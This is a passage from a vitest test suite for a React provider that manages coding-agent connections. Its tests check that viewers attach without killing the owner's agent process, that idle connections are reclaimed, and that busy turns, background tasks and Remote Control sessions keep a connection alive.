import type { PickTaken } from "@/contexts/acp/actions-context"
import { useEffect } from "react"
import { act, cleanup, render } from "@testing-library/react"
import { useTranslations } from "next-intl"
import {
  afterEach,
  beforeEach,
  describe,
  expect,
  it,
  vi,
  type Mock,
} from "vitest"
import {
  AcpConnectionsProvider,
  modeOptionsPointedAt,
  modesFollowingModeOption,
  useAcpActions,
  useAcpEvent,
  useConnectionStore,
} from "@/contexts/acp-connections-context"
import { STREAM_FLUSH_MAX_MS } from "@/contexts/acp/intake"
import {
  CONNECTION_IDLE_TIMEOUT_MS,
  CONNECTION_KEEPALIVE_INTERVAL_MS,
  IDLE_SWEEP_INTERVAL_MS,
} from "@/lib/constants"
import { resetCollabTrees } from "@/hooks/use-collab-tree"
import {
  collabAgentFixture,
  collabTreeFixture,
} from "@/lib/collab-test-fixtures"
import { TaskProvider } from "@/contexts/task-context"
import { useConnectionLifecycle } from "@/hooks/use-connection-lifecycle"
import { subscribe } from "@/lib/platform"
import { saveConfigPreference } from "@/lib/selector-prefs-storage"
import type { AttachHandlers } from "@/lib/transport/types"
import type { AgentRequest } from "@/lib/agent-contract"
import { acpGoalControl, acpPromptOutcome, acpSetConfigOption } from "@/lib/api"
import { TurnBusyError } from "@/lib/turn-busy"
import { getConversationSource } from "@/lib/api/conversation-source"
import { getTranscriptSnapshot } from "@/lib/api/transcript"
import { notifyRequestOpened } from "@/lib/request-notify"
import {
  resetConversationRuntimeStore,
  selectOpenRequests,
  useConversationRuntimeStore,
} from "@/stores/conversation-runtime-store"
import {
  resetConversationSourcesForTest,
  useConversationSourceStore,
} from "@/stores/conversation-source-store"
import {
  resetAppWorkspaceStore,
  useAppWorkspaceStore,
} from "@/stores/app-workspace-store"
import type {
  DbConversationSummary,
  EventEnvelope,
  FolderDetail,
  LiveSessionSnapshot,
  SessionConfigOptionInfo,
  ToolApprovalInfo,
  UserMessageBlock,
} from "@/lib/types"

// Shared spies + a stub EventStream. `vi.hoisted` runs before the mock
// factories so they can close over this state. Mocking `getEventStream` to a
// non-null stub forces the "web / attach" transport path: the mount listener
// effect sets `listenerReadyRef` synchronously (so `waitForListenerReady` is a
// no-op) and `attachToLive` / the owner spawn both route through
// `stream.attach`.
const h = vi.hoisted(() => {
  const attach = vi.fn(() => ({ detach: vi.fn() }))
  const stream = { attach }
  return {
    attach,
    stream,
    // getEventStream() returns this — default the web/attach stub; set to null
    // per-test to exercise the desktop firehose path.
    eventStreamValue: stream as { attach: typeof attach } | null,
    actions: null as unknown as ReturnType<typeof useAcpActions> | null,
    store: null as unknown as ReturnType<typeof useConnectionStore> | null,
    // api spies
    acpGetAgentStatus: vi.fn(),
    acpFollowConversation: vi.fn(),
    acpConnect: vi.fn(),
    acpPrewarm: vi.fn(async () => true),
    acpDisconnect: vi.fn(),
    acpGetSessionSnapshot: vi.fn(),
    acpTouchConnection: vi.fn(),
    acpCancel: vi.fn(),
    acpCursorTrustWorkspace: vi.fn(),
    getCollabTree: vi.fn(),
    denormalizeSnapshot: vi.fn(),
    // Stable across renders so tests can assert on what the error handler
    // routes to the OS notification.
    notifyDesktop: vi.fn(async () => true),
    // The taskbar / Dock request that rides along with every OS notification.
    requestWindowAttention: vi.fn(async () => true),
    toastWarning: vi.fn(),
    toastError: vi.fn(),
    toastInfo: vi.fn(),
    toastDismiss: vi.fn(),
    // The status-bar alert list — where every notified warning/error is kept.
    recordAlert: vi.fn(),
    // Where a connection's advertised commands are filed for its transcripts.
    rememberAdvertisedCommands: vi.fn(),
    openSettingsWindow: vi.fn(async () => {}),
    // Every `t(key, values)` this render made. The mock below still returns
    // the bare key (what most assertions compare against), so interpolated
    // values would otherwise be unobservable — this is how a test checks the
    // *arguments* a message was built with, not just which key was picked.
    tCalls: [] as Array<[string, Record<string, unknown> | undefined]>,
  }
})

vi.mock("next-intl", () => ({
  useTranslations: () => (key: string, values?: Record<string, unknown>) => {
    h.tCalls.push([key, values])
    return key
  },
}))

vi.mock("@/lib/platform", () => ({
  subscribe: vi.fn(async () => () => {}),
  getEventStream: () => h.eventStreamValue,
}))

// The transcript feed (`agent://event`): the intake is tested on its own
// (`contexts/acp/intake.test.ts`); here a test can push envelopes through
// `agentFeed.listener`, and answer transcript snapshots through
// `agentFeed.snapshot` (by default they never arrive).
const agentFeed = vi.hoisted(() => ({
  listener: null as ((envelope: unknown) => void) | null,
  snapshot: (() => new Promise(() => {})) as (
    connectionId: string
  ) => Promise<unknown>,
}))

vi.mock("@/lib/api/transcript", () => ({
  getTranscriptSnapshot: vi.fn((connectionId: string) =>
    agentFeed.snapshot(connectionId)
  ),
  getTranscriptPage: vi.fn(),
  getTranscriptItems: vi.fn(async () => ({})),
  subscribeAgentEvents: vi.fn((listener: (envelope: unknown) => void) => {
    agentFeed.listener = listener
    return () => {
      if (agentFeed.listener === listener) agentFeed.listener = null
    }
  }),
}))

vi.mock("@/lib/api/conversation-source", async (importOriginal) => ({
  ...(await importOriginal<typeof import("@/lib/api/conversation-source")>()),
  getConversationSource: vi.fn(),
}))

vi.mock("@/lib/request-notify", () => ({
  notifyRequestOpened: vi.fn(),
  requestDelegated: vi.fn(() => false),
}))

vi.mock("@/contexts/active-folder-context", () => ({
  useActiveFolder: () => ({ activeFolder: { path: "/tmp/x", name: "x" } }),
}))

vi.mock("@/lib/desktop-notification", () => ({
  notifyDesktop: h.notifyDesktop,
  // Snapshot replay wraps its dispatch in this; the real one only sets a
  // depth counter, so running the body straight through is faithful.
  withDesktopNotificationsSuppressed: (fn: () => unknown) => fn(),
}))

vi.mock("@/lib/window-attention", () => ({
  requestWindowAttention: h.requestWindowAttention,
  // Same as its notification twin: the real one only sets a depth counter.
  withWindowAttentionSuppressed: (fn: () => unknown) => fn(),
}))

vi.mock("sonner", () => ({
  toast: {
    warning: h.toastWarning,
    error: h.toastError,
    info: h.toastInfo,
    dismiss: h.toastDismiss,
  },
}))

vi.mock("@/contexts/alert-context", () => ({ recordAlert: h.recordAlert }))

vi.mock("@/lib/advertised-commands-store", () => ({
  rememberAdvertisedCommands: h.rememberAdvertisedCommands,
}))

vi.mock("@/lib/selector-prefs-storage", () => ({
  getSavedPrefsForConnect: () => ({ modeId: undefined, configValues: {} }),
  saveModePreference: vi.fn(),
  saveConfigPreference: vi.fn(),
}))

vi.mock("@/lib/snapshot-denormalize", () => ({
  denormalizeSnapshot: h.denormalizeSnapshot,
}))

vi.mock("@/lib/api", () => ({
  acpGetAgentStatus: h.acpGetAgentStatus,
  acpFollowConversation: h.acpFollowConversation,
  acpConnect: h.acpConnect,
  acpPrewarm: h.acpPrewarm,
  acpDisconnect: h.acpDisconnect,
  acpGetSessionSnapshot: h.acpGetSessionSnapshot,
  getCollabTree: h.getCollabTree,
  acpPrompt: vi.fn(),
  acpPromptOutcome: vi.fn(),
  acpSetMode: vi.fn(),
  acpSetConfigOption: vi.fn(),
  acpGoalControl: vi.fn(),
  acpCancel: h.acpCancel,
  acpCursorTrustWorkspace: h.acpCursorTrustWorkspace,
  acpTouchConnection: h.acpTouchConnection,
  openSettingsWindow: h.openSettingsWindow,
  // Imported by the conversation runtime store (a real dependency of the
  // provider via the background-activity bridge). The settled path no longer
  // refetches (it flips the launch card in-memory); reject any stray call so a
  // regression that reintroduces a settle-triggered refetch fails loudly.
  getFolderConversation: vi.fn(async () => {
    throw new Error("detail not seeded in this suite")
  }),
}))

function Probe() {
  const actions = useAcpActions()
  const store = useConnectionStore()
  // Capture in an effect (not during render) so the lint rule that forbids
  // mutating external state mid-render stays happy; mountProvider flushes
  // effects before any test reads h.actions.
  useEffect(() => {
    h.actions = actions
    h.store = store
  }, [actions, store])
  return null
}

async function mountProvider() {
  render(
    <AcpConnectionsProvider>
      <Probe />
    </AcpConnectionsProvider>
  )
  await act(async () => {})
}

const TAB = "conv-1-claude_code-42"

/** What a connect comes to. */
const opened = (connectionId: string, started = true) => ({
  connectionId,
  started,
})

beforeEach(() => {
  agentFeed.snapshot = () => new Promise(() => {})
  vi.mocked(getTranscriptSnapshot).mockClear()
  h.attach.mockClear()
  h.store = null
  h.eventStreamValue = h.stream
  h.acpGetAgentStatus.mockReset()
  h.acpFollowConversation.mockReset()
  h.acpConnect.mockReset()
  h.acpPrewarm.mockReset()
  h.acpPrewarm.mockResolvedValue(true)
  h.acpDisconnect.mockReset()
  h.acpGetSessionSnapshot.mockReset()
  h.denormalizeSnapshot.mockReset()
  h.denormalizeSnapshot.mockReturnValue({
    connectionId: "owner-conn",
    status: "connected",
    hasPrompted: false,
    sessionId: null,
    modes: null,
    configOptions: null,
    availableCommands: null,
    usage: null,
    promptSuggestion: null as string | null,
    remoteControl: null as { session_url: string | null } | null,
    pendingUserMessage: null,
    promptCapabilities: null,
    selectorsReady: false,
    supportsFork: false,
    configStale: false,
    configStaleKind: null,
    lastError: null,
    lastErrorCode: null,
    lastErrorLevel: "error",
    eventSeq: 0,
    agentsAtWork: [],
    agentsMail: false,
    agentsAsks: false,
  })
  // Agent is installed + available so the connect preflight passes.
  h.acpGetAgentStatus.mockResolvedValue({
    agent_type: "claude_code",
    enabled: true,
    available: true,
    installed_version: "1.0.0",
    host_tools_agent_mode: false,
  })
  h.acpConnect.mockResolvedValue(opened("spawned-conn"))
  h.acpDisconnect.mockResolvedValue(undefined)
  h.acpGetSessionSnapshot.mockResolvedValue(null)
  h.acpTouchConnection.mockReset()
  // Default: the backend still holds every connection under test. The liveness
  // probe treats `false` as "gone", so a default of `undefined` would settle
  // healthy connections in unrelated suites.
  h.acpTouchConnection.mockResolvedValue(true)
  h.acpCancel.mockReset()
  h.acpCancel.mockResolvedValue(undefined)
  h.acpCursorTrustWorkspace.mockReset()
  h.tCalls.length = 0
  h.toastWarning.mockClear()
  h.toastError.mockClear()
  h.toastInfo.mockClear()
  h.toastDismiss.mockClear()
  h.recordAlert.mockClear()
  h.rememberAdvertisedCommands.mockClear()
  h.openSettingsWindow.mockClear()
})

function latestAttachHandlers(): AttachHandlers {
  const calls = h.attach.mock.calls as unknown as Array<
    [unknown, unknown, AttachHandlers]
  >
  const call = calls[calls.length - 1]
  expect(call).toBeTruthy()
  if (!call) throw new Error("expected attach handlers")
  return call[2]
}

function emitAcpEvent(handlers: AttachHandlers, envelope: EventEnvelope) {
  act(() => {
    handlers.onEvent(envelope)
  })
}

function startSessionTurn() {
  const handlers = latestAttachHandlers()
  emitAcpEvent(handlers, {
    seq: 1,
    connection_id: "spawned-conn",
    type: "session_started",
    session_id: "sess-1",
  })
  emitAcpEvent(handlers, {
    seq: 2,
    connection_id: "spawned-conn",
    type: "status_changed",
    status: "prompting",
  })
  return handlers
}

function hydrateSnapshot(
  handlers: AttachHandlers,
  snapshot: LiveSessionSnapshot
) {
  act(() => {
    handlers.onSnapshot(snapshot, snapshot.event_seq)
  })
}

/** The fields every mocked `denormalizeSnapshot` patch carries — an idle,
 *  error-free snapshot of the "spawned-conn" connection. */
function snapshotBase() {
  return {
    connectionId: "spawned-conn",
    status: "connected",
    hasPrompted: false,
    sessionId: null,
    modes: null,
    configOptions: null,
    availableCommands: null,
    usage: null,
    promptSuggestion: null as string | null,
    remoteControl: null as { session_url: string | null } | null,
    pendingUserMessage: null,
    promptCapabilities: null,
    selectorsReady: false,
    supportsFork: false,
    configStale: false,
    configStaleKind: null,
    backgroundOutstanding: 0,
    backgroundTasks: [],
    agentsAtWork: [],
    agentsMail: false,
    agentsAsks: false,
    lastError: null as string | null,
    lastErrorCode: null as string | null,
    lastErrorLevel: "error",
  }
}

describe("AcpConnectionsProvider cross-client viewer lifecycle", () => {
  it("attaches as a viewer (no spawn) when a live connection is discovered", async () => {
    h.acpFollowConversation.mockResolvedValue({
      connection_id: "owner-conn",
      event_seq: 5,
    })
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })

    // Discovery ran for the conversation (with the sessionId + agentType
    // fallback), and we attached to the owner's connection instead of spawning.
    expect(h.acpFollowConversation).toHaveBeenCalledWith(
      42,
      "sess-1",
      "claude_code",
      expect.objectContaining({ untilAnswered: true })
    )
    expect(h.acpConnect).not.toHaveBeenCalled()
    // COLD attach: a viewer has applied no prior events, so it must request a
    // full snapshot (sinceSeq undefined) — NOT the discovered event_seq, which
    // could yield only a post-cursor replay and miss all earlier live state.
    expect(h.attach).toHaveBeenCalledWith(
      "owner-conn",
      { sinceSeq: undefined },
      expect.anything()
    )
  })

  it("spawns + owns when no live connection is discovered", async () => {
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })

    expect(h.acpFollowConversation).toHaveBeenCalledWith(
      42,
      "sess-1",
      "claude_code",
      expect.objectContaining({ untilAnswered: true })
    )
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
    expect(h.attach).toHaveBeenCalledWith(
      "spawned-conn",
      expect.anything(),
      expect.anything()
    )
  })

  it("a SECOND local surface joins the connection this client owns instead of spawning another agent", async () => {
    // The canvas expands a conversation that is already open in a workspace
    // tab. Two surfaces, two contextKeys, ONE agent process: the second must
    // take the viewer path exactly like a second browser client does.
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    expect(h.acpConnect).toHaveBeenCalledTimes(1)

    h.actions!.registerOpenTabKeys(new Set([TAB]))
    startSessionTurn()

    // Discovery now finds the connection THIS client owns under `TAB`.
    h.acpFollowConversation.mockResolvedValue({
      connection_id: "spawned-conn",
      event_seq: 3,
    })
    await act(async () => {
      await h.actions!.connect(
        "canvas-node-7",
        "claude_code",
        "/tmp/x",
        "sess-1",
        42
      )
    })

    // No second spawn, and the new surface is a non-owning viewer — so its
    // teardown detaches instead of killing the tab's agent.
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
    expect(h.store!.getConnection("canvas-node-7")?.isViewer).toBe(true)
    expect(h.store!.getConnection(TAB)?.isViewer).toBe(false)
  })

  it.each(["viewer", "delegation child"] as const)(
    "does not move a %s with a matching session",
    async (kind) => {
      const id = "spawned-conn"
      h.acpFollowConversation.mockResolvedValue({
        connection_id: id,
        event_seq: 0,
      })
      await mountProvider()
      await act(async () => {
        if (kind === "viewer") {
          await h.actions!.connect(id, "claude_code", undefined, "sess-1", 42)
        } else {
          h.actions!.attachDelegationChild({
            connectionId: id,
            parentConnectionId: "parent",
            agentType: "claude_code",
          })
        }
      })
      startSessionTurn()
      const original = h.store!.getConnection(id)
      expect(original?.sessionId).toBe("sess-1")

      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", undefined, "sess-1", 42)
      })
      expect(h.store!.getConnection(id)).toBe(original)
      expect(h.store!.getConnection(TAB)?.isViewer).toBe(true)
      expect(h.acpConnect).not.toHaveBeenCalled()
    }
  )

  it("rescues a closed draft's live turn under its persisted key", async () => {
    const draft = "new-123"
    await mountProvider()
    await act(async () => {
      h.actions!.registerOpenTabKeys(new Set([draft]))
      h.actions!.setActiveKey(draft)
      await h.actions!.connect(draft, "claude_code", "/tmp/x")
    })
    startSessionTurn()

    await act(async () => {
      h.actions!.releaseActiveKey(draft)
      h.actions!.registerOpenTabKeys(new Set([TAB]))
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    expect(h.store!.getConnection(draft)).toBeUndefined()
    expect(h.store!.getConnection(TAB)).toMatchObject({
      connectionId: "spawned-conn",
      status: "prompting",
      isViewer: false,
    })
    expect(h.attach).toHaveBeenLastCalledWith(
      "spawned-conn",
      { sinceSeq: 2 },
      expect.anything()
    )
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
  })

  it("never demotes a surface to a viewer of its OWN connection", async () => {
    // The guard this narrowing had to preserve: re-connecting the same key
    // must not turn its owner entry into a viewer, or nothing would ever
    // `acpDisconnect` and the agent process would leak.
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })

    h.acpFollowConversation.mockResolvedValue({
      connection_id: "spawned-conn",
      event_seq: 3,
    })
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-2", 42)
    })

    expect(h.store!.getConnection(TAB)?.isViewer).toBe(false)
  })

  it("skips discovery entirely when no persisted conversationId is given", async () => {
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    expect(h.acpFollowConversation).not.toHaveBeenCalled()
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
  })

  it("keeps a draft's one connection when it is asked for again", async () => {
    // As when its agent is reported missing and then found: the gate in front
    // of the connect closes and opens again over a connection that is up.
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x")
    })
    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x")
    })

    expect(h.acpConnect).toHaveBeenCalledTimes(1)
    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("spawned-conn")
  })

  it("viewer teardown detaches WITHOUT acpDisconnect (never kills the owner's agent)", async () => {
    h.acpFollowConversation.mockResolvedValue({
      connection_id: "owner-conn",
      event_seq: 0,
    })
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    expect(h.acpConnect).not.toHaveBeenCalled()

    await act(async () => {
      await h.actions!.disconnect(TAB)
    })

    // The critical safety property: a viewer must never disconnect the backend
    // connection — it belongs to another client.
    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })

  it("replacing a viewer (changed params) detaches WITHOUT acpDisconnect", async () => {
    // A re-connect at the same tab with a different workingDir hits the
    // replace-existing path. If the existing entry is a viewer, that path must
    // NOT acpDisconnect the owner's connection.
    h.acpFollowConversation.mockResolvedValue({
      connection_id: "owner-conn",
      event_seq: 0,
    })
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/other", "sess-1", 42)
    })

    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })

  it("owner teardown DOES acpDisconnect its own connection", async () => {
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    expect(h.acpConnect).toHaveBeenCalledTimes(1)

    await act(async () => {
      await h.actions!.disconnect(TAB)
    })

    expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn")
  })

  it("desktop viewer torn down DURING snapshot fetch is neither hydrated nor routed", async () => {
    // Desktop firehose path (no EventStream). If the viewer's tab disconnects
    // while acpGetSessionSnapshot is in flight, the resumed attach must NOT
    // hydrate, or install reverse-map routing for, a viewer that no longer
    // exists.
    h.eventStreamValue = null
    h.acpFollowConversation.mockResolvedValue({
      connection_id: "owner-conn",
      event_seq: 0,
    })
    let resolveSnapshot: (v: unknown) => void = () => {}
    h.acpGetSessionSnapshot.mockImplementation(
      () =>
        new Promise((res) => {
          resolveSnapshot = res
        })
    )
    await mountProvider()

    // Start the viewer connect; it suspends on the pending snapshot AFTER
    // dispatching CONNECTION_CREATED (the entry now exists in the store).
    let connectPromise: Promise<void> | undefined
    await act(async () => {
      connectPromise = h.actions!.connect(TAB, "claude_code", "/tmp/x", "s", 42)
    })
    // Tear the viewer down while the snapshot is still in flight.
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    // Snapshot resolves only AFTER teardown; the resumed attach must bail.
    await act(async () => {
      resolveSnapshot({ connection_id: "owner-conn" })
      await connectPromise
    })

    expect(h.denormalizeSnapshot).not.toHaveBeenCalled()
    // And teardown never killed the owner's connection.
    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })
})

// Single-clicking a sidebar conversation opens a PREVIEW tab; the next
// single-click replaces it. That release must never end a turn the user only
// clicked in to watch — an owner's acpDisconnect kills the agent CLI mid-turn,
// which the agent writes into its transcript as an interrupted request.
describe("AcpConnectionsProvider preview-tab release (disconnectIfIdle)", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  it("keeps a PROMPTING owner alive when its preview tab is replaced", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })

    await act(async () => {
      await h.actions!.disconnectIfIdle(TAB)
    })

    expect(h.acpDisconnect).not.toHaveBeenCalled()
    // Left in the store, still streaming: the idle sweep reclaims it once the
    // turn settles (the tab is gone, so nothing else keeps it alive).
    expect(h.store!.getConnection(TAB)?.status).toBe("prompting")
  })

  describe("a turn that finishes after its tab went away", () => {
    // No tab owns TAB any more — the notification is the only way the user
    // learns this turn finished, so it must still say which session it was,
    // not name the window's active folder ("x").
    function seedConversation(id: number, externalId: string) {
      useAppWorkspaceStore.setState({
        allFolders: [
          { id: 7, name: "api", alias: null, kind: "regular" },
        ] as unknown as FolderDetail[],
        conversations: [
          {
            id,
            folder_id: 7,
            title: "Fix the flaky upload test",
            agent_type: "claude_code",
            external_id: externalId,
          },
        ] as unknown as DbConversationSummary[],
      })
    }

    async function finishTurnAfterRelease(
      handlers: AttachHandlers,
      seq: number
    ) {
      emitAcpEvent(handlers, {
        seq,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      })
      await act(async () => {
        await h.actions!.disconnectIfIdle(TAB)
      })
      h.notifyDesktop.mockClear()
      emitAcpEvent(handlers, {
        seq: seq + 1,
        connection_id: "spawned-conn",
        type: "turn_complete",
        session_id: "sess-1",
        stop_reason: "end_turn",
      })
    }

    const namesTheSession = () =>
      expect(h.notifyDesktop).toHaveBeenCalledWith(
        "turn_complete",
        expect.objectContaining({
          title: "Fix the flaky upload test",
          redactedTitle: "api - Codeg",
          body: "api · notificationTurnComplete",
        })
      )

    afterEach(() => {
      resetAppWorkspaceStore()
    })

    it("names the conversation it connected to, even after a /clear", async () => {
      // Claude `/clear` re-points the row at its new transcript while the ACP
      // session keeps its id: the two no longer match, the row id still does.
      seedConversation(42, "transcript-after-clear")
      const handlers = await connectOwner()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "session_started",
        session_id: "sess-1",
      })

      await finishTurnAfterRelease(handlers, 2)

      namesTheSession()
    })

    it("names a new conversation by the row its first send linked", async () => {
      seedConversation(43, "sess-1")
      h.acpFollowConversation.mockResolvedValue(null)
      await mountProvider()
      await act(async () => {
        // A draft connects before it has a row.
        await h.actions!.connect(TAB, "claude_code", "/tmp/x")
      })
      const handlers = latestAttachHandlers()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "conversation_linked",
        conversation_id: 43,
        folder_id: 7,
      })

      await finishTurnAfterRelease(handlers, 2)

      namesTheSession()
    })
  })

  // The transcript watcher only counts work that leaves a Claude transcript
  // trace. A codex background terminal (or a Claude Monitor task) is announced
  // on the AIR async-task channel and nowhere else, so the watcher's count stays
  // 0 while it runs — the gate has to read the task table as well.
  it("keeps an owner alive while an AIR async task is still running", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "async_task",
      delta: {
        task_id: "call_bg_1",
        spawned: true,
        name: "npm run dev",
        task_type: "shell",
        can_stop: true,
      },
    })
    expect(h.store!.getConnection(TAB)?.backgroundOutstanding).toBe(0)

    await act(async () => {
      await h.actions!.disconnectIfIdle(TAB)
    })
    expect(h.acpDisconnect).not.toHaveBeenCalled()

    // Settled, it is an idle owner like any other.
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "async_task",
      delta: { task_id: "call_bg_1", spawned: false, state: "completed" },
    })
    await act(async () => {
      await h.actions!.disconnectIfIdle(TAB)
    })
    expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
  })

  it("keeps an owner alive while Remote Control is on", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "remote_control",
      remote_control: { session_url: "https://claude.ai/code/session_01" },
    })

    await act(async () => {
      await h.actions!.disconnectIfIdle(TAB)
    })

    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })

  // Agents go on after the turn that started them, and their reports come back
  // to this connection.
  it("keeps the connection of a conversation whose agents work until they are through", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "agents_at_work",
      agents: [{ conversation_id: 9, title: "tests" }],
    })

    await act(async () => {
      await h.actions!.disconnectIfIdle(TAB)
    })
    expect(h.acpDisconnect).not.toHaveBeenCalled()

    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "agents_at_work",
      agents: [],
    })
    await act(async () => {
      await h.actions!.disconnectIfIdle(TAB)
    })
    expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
  })

  // A client that attaches meanwhile (a reload, a second window) never saw the
  // event; the snapshot is how it learns.
  it("learns of agents at work from the snapshot", async () => {
    const handlers = await connectOwner()
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      eventSeq: 5,
      agentsAtWork: [{ conversation_id: 9, title: "tests" }],
    })
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)

    await act(async () => {
      await h.actions!.disconnectIfIdle(TAB)
    })

    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })

  it("disconnects an IDLE owner right away (the reclaim this release exists for)", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })

    await act(async () => {
      await h.actions!.disconnectIfIdle(TAB)
    })

    expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
    expect(h.store!.getConnection(TAB)).toBeUndefined()
  })

  it("detaches a mid-turn VIEWER without killing the owner's agent", async () => {
    h.acpFollowConversation.mockResolvedValue({
      connection_id: "owner-conn",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "owner-conn",
      type: "status_changed",
      status: "prompting",
    })

    await act(async () => {
      await h.actions!.disconnectIfIdle(TAB)
    })

    // A viewer never owns the backend process, so busy or not it detaches —
    // and the idle sweep skips viewers, so leaving one would leak its stream.
    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)).toBeUndefined()
  })
})

// The provider unmounting under a live page (the whole workspace tree swapped
// out — the i18n boot gate does it while a new locale's messages load) is no
// more a request to stop work than a closed tab is: a busy owner is left to the
// sweeps, an idle one is still reclaimed at once.
//
// Desktop firehose path only: that is where an owner is routed through the
// reverse map the cleanup walks. The web attach path never routes one there,
// so its provider unmount detaches streams and disconnects nothing.
describe("AcpConnectionsProvider unmount teardown (desktop)", () => {
  beforeEach(() => {
    h.eventStreamValue = null
    vi.mocked(subscribe).mockClear()
  })

  async function connectOwner() {
    h.acpFollowConversation.mockResolvedValue(null)
    const view = render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
    await act(async () => {})
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    const onEvent = vi.mocked(subscribe).mock.calls[0]![1] as (
      envelope: EventEnvelope
    ) => void
    const emit = (envelope: EventEnvelope) =>
      act(() => {
        onEvent(envelope)
      })
    emit({
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    expect(h.store!.getConnection(TAB)?.status).toBe("connected")
    return { emit, unmount: view.unmount }
  }

  it("leaves a mid-turn owner running", async () => {
    const { emit, unmount } = await connectOwner()
    emit({
      seq: 2,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })

    unmount()

    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })

  it("leaves an owner with a running async task alive", async () => {
    const { emit, unmount } = await connectOwner()
    emit({
      seq: 2,
      connection_id: "spawned-conn",
      type: "async_task",
      delta: {
        task_id: "bash_1",
        spawned: true,
        name: "tail the dev server log",
        task_type: "shell",
        can_stop: true,
      },
    })

    unmount()

    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })

  it("still reclaims an idle owner", async () => {
    const { unmount } = await connectOwner()

    unmount()

    expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
  })
})

// Two views of one conversation share its backend connection (the first owns
// it, the second attaches as a viewer) and show its one transcript.
describe("AcpConnectionsProvider two views of one conversation", () => {
  const DRAWER = "drawer-42"

  // The wiring both real surfaces share: the lifecycle hook and the
  // transcript's binding.
  function View({
    contextKey,
    session,
  }: {
    contextKey: string
    session: number
  }) {
    useConnectionLifecycle({
      contextKey,
      agentType: "claude_code",
      isActive: true,
      workingDir: "/tmp/x",
      sessionId: "sess-1",
      conversationId: 42,
    })
    const { bindTranscriptView } = useAcpActions()
